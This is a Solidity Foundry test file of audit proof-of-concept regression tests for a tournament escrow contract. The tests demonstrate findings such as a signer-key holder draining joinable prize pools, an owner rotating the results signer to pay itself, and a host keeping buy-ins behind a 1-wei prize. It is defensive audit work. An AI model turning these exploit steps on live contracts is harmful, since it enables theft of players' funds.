// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import {Test} from "forge-std/Test.sol";
import {TournamentEscrow} from "../../src/TournamentEscrow.sol";
import {VeilCards} from "@seal-forge/VeilCards.sol";
import {MockBzB} from "../mocks/Mocks.sol";

/// @dev Accepts POL but refuses every ERC-1155 (e.g. a minimal smart wallet).
contract PolOnlyWallet {
    function joinT(TournamentEscrow e, uint256 id) external payable {
        e.join{value: msg.value}(id);
    }

    function claimT(TournamentEscrow e, uint256 id) external {
        e.claim(id);
    }

    receive() external payable {}
}

/// Independent audit PoCs (defense-in-depth regression tests). On the audited commit 054970c each
/// test_poc_* passes, i.e. it DEMONSTRATES the finding. The fix commit flips them.
contract AuditPoC is Test {
    TournamentEscrow escrow;
    MockBzB bzb;
    VeilCards cards;

    uint256 serverKey = 0x5E4E4;
    address safe = address(0x5AFE);
    address creator = address(0xC0);
    address[] players;

    function setUp() public {
        vm.warp(1_800_000_000);
        bzb = new MockBzB();
        cards = new VeilCards();
        cards.seal(1, 1, 1, keccak256("a"), "ipfs://bafybeigdyrztm2mreqzh4ogxlc5gv3hm7y7hz3jb4uahlhj3d3kxolkeqa/1.json");
        cards.setMinter(address(this));
        address[] memory allowed = new address[](1);
        allowed[0] = address(cards);
        escrow = new TournamentEscrow(address(bzb), vm.addr(serverKey), safe, allowed, 5, safe);
        for (uint256 i = 0; i < 6; i++) {
            address p = address(uint160(0x1000 + i));
            players.push(p);
            vm.deal(p, 100 ether);
        }
        vm.deal(creator, 1_000 ether);
        cards.mint(creator, 1, 10);
    }

    function _one() internal pure returns (uint16[] memory s) {
        s = new uint16[](1);
        s[0] = 10_000;
    }

    function _create(uint128 buyIn, uint128 guaranteed, bool toPool) internal returns (uint256 id) {
        TournamentEscrow.Config memory c = TournamentEscrow.Config({
            token: address(0),
            buyIn: buyIn,
            guaranteed: guaranteed,
            maxPlayers: 8,
            minPlayers: 2,
            buyInsToPool: toPool,
            startTime: uint64(block.timestamp + 1 hours),
            playWindow: 1 days,
            splitBps: _one()
        });
        vm.prank(creator);
        id = escrow.createTournament{value: guaranteed}(
            c, new TournamentEscrow.CardPrize[](0), new TournamentEscrow.JoinerBonus[](0)
        );
    }

    function _sig(uint256 key, uint256 id, address[] memory w) internal view returns (bytes memory) {
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(key, escrow.resultDigest(id, w));
        return abi.encodePacked(r, s, v);
    }

    function _w(address a) internal pure returns (address[] memory w) {
        w = new address[](1);
        w[0] = a;
    }

    /// M-1: whoever holds the results-signer key can buy a seat in ANY tournament still taking joins and
    /// crown itself the moment joins close; there is no review window. Exposure = every joinable pool at once.
    function test_poc_M1_signerKeyHolderTakesEveryJoinablePool() public {
        address attacker = address(0xBAD);
        vm.deal(attacker, 10 ether);
        uint256 a = _create(1 ether, 50 ether, true);
        uint256 b = _create(1 ether, 30 ether, true);
        for (uint256 i = 0; i < 4; i++) {
            vm.prank(players[i]);
            escrow.join{value: 1 ether}(a);
            vm.prank(players[i]);
            escrow.join{value: 1 ether}(b);
        }
        vm.startPrank(attacker);
        escrow.join{value: 1 ether}(a);
        escrow.join{value: 1 ether}(b);
        vm.stopPrank();
        vm.warp(block.timestamp + 1 hours); // joins close, finalize opens in the same second
        uint256 before = attacker.balance;
        vm.startPrank(attacker);
        escrow.finalizeAndClaim(a, _w(attacker), _sig(serverKey, a, _w(attacker)));
        escrow.finalizeAndClaim(b, _w(attacker), _sig(serverKey, b, _w(attacker)));
        vm.stopPrank();
        // 80 POL of creator guarantees + 8 honest buy-ins (less 5 bps) taken in two transactions.
        assertGt(attacker.balance - before, 87 ether);
    }

    /// M-2: "the owner can never touch player funds" does not hold. The owner Safe rotates the signer to a
    /// key it controls and buys a seat, then pays itself. No timelock, no per-tournament signer snapshot.
    function test_poc_M2_ownerRotatesSignerAndPaysItself() public {
        uint256 id = _create(1 ether, 20 ether, true);
        for (uint256 i = 0; i < 5; i++) {
            vm.prank(players[i]);
            escrow.join{value: 1 ether}(id);
        }
        uint256 ownerKey = 0x0E4E4;
        address ownerSeat = vm.addr(ownerKey);
        vm.deal(ownerSeat, 1 ether);
        vm.prank(safe);
        escrow.setResultsSigner(ownerSeat);
        vm.prank(ownerSeat);
        escrow.join{value: 1 ether}(id);
        vm.warp(block.timestamp + 1 hours);
        bytes memory sig = _sig(ownerKey, id, _w(ownerSeat));
        vm.prank(ownerSeat);
        escrow.finalizeAndClaim(id, _w(ownerSeat), sig);
        assertGt(ownerSeat.balance, 25 ether);
    }

    /// M-2 (variant): for a tournament already running, a rotation lets the owner's new key re-rank the
    /// existing entrants (e.g. crown a colluding entrant) instead of the server's result.
    function test_poc_M2_rotationTransfersAuthorityOverRunningTournament() public {
        uint256 id = _create(1 ether, 0, true);
        for (uint256 i = 0; i < 4; i++) {
            vm.prank(players[i]);
            escrow.join{value: 1 ether}(id);
        }
        vm.warp(block.timestamp + 2 hours); // running; the server's signed result names players[0]
        bytes memory honest = _sig(serverKey, id, _w(players[0]));
        uint256 newKey = 0x0E4E5;
        vm.prank(safe);
        escrow.setResultsSigner(vm.addr(newKey));
        vm.expectRevert(TournamentEscrow.BadSignature.selector);
        escrow.finalize(id, _w(players[0]), honest);
        escrow.finalize(id, _w(players[3]), _sig(newKey, id, _w(players[3])));
        (,,,, address[] memory winners) = escrow.getTournament(id);
        assertEq(winners[0], players[3]);
    }

    /// L-1: a winner that can take POL but not ERC-1155 loses its POL prize too (claim is all-or-nothing).
    function test_poc_L1_cardRefusalBlocksTokenPrize() public {
        TournamentEscrow.CardPrize[] memory prizes = new TournamentEscrow.CardPrize[](1);
        prizes[0] = TournamentEscrow.CardPrize({nft: address(cards), id: 1, amount: 1, place: 0});
        TournamentEscrow.Config memory c = TournamentEscrow.Config({
            token: address(0),
            buyIn: 1 ether,
            guaranteed: 0,
            maxPlayers: 4,
            minPlayers: 2,
            buyInsToPool: true,
            startTime: uint64(block.timestamp + 1 hours),
            playWindow: 1 days,
            splitBps: _one()
        });
        vm.startPrank(creator);
        cards.setApprovalForAll(address(escrow), true);
        uint256 id = escrow.createTournament(c, prizes, new TournamentEscrow.JoinerBonus[](0));
        vm.stopPrank();
        PolOnlyWallet w = new PolOnlyWallet();
        w.joinT{value: 1 ether}(escrow, id);
        vm.prank(players[0]);
        escrow.join{value: 1 ether}(id);
        vm.warp(block.timestamp + 1 hours);
        escrow.finalize(id, _w(address(w)), _sig(serverKey, id, _w(address(w))));
        vm.expectRevert();
        w.claimT(escrow, id);
        assertEq(address(w).balance, 0);
    }

    /// L-2: host-take mode accepts a 1-wei "guaranteed" prize, so the host keeps every buy-in.
    function test_poc_L2_hostTakeWithDustPrize() public {
        uint256 id = _create(1 ether, 1, false);
        for (uint256 i = 0; i < 6; i++) {
            vm.prank(players[i]);
            escrow.join{value: 1 ether}(id);
        }
        vm.warp(block.timestamp + 1 hours);
        escrow.finalize(id, _w(players[0]), _sig(serverKey, id, _w(players[0])));
        assertEq(escrow.shareOf(id, 0), 1); // the champion's whole prize: 1 wei
        uint256 before = creator.balance;
        vm.prank(creator);
        escrow.claimHost(id);
        assertEq(creator.balance - before, 6 ether - (6 ether * 5) / 10_000);
    }

    /// Info: the result signature is valid from the first second of the play window, before any match.
    function test_poc_I_finalizeAtStartBeforeAnyMatch() public {
        uint256 id = _create(1 ether, 0, true);
        for (uint256 i = 0; i < 2; i++) {
            vm.prank(players[i]);
            escrow.join{value: 1 ether}(id);
        }
        vm.warp(block.timestamp + 1 hours);
        escrow.finalize(id, _w(players[1]), _sig(serverKey, id, _w(players[1])));
        assertEq(uint8(escrow.isRefundable(id) ? 1 : 0), 0);
    }
}
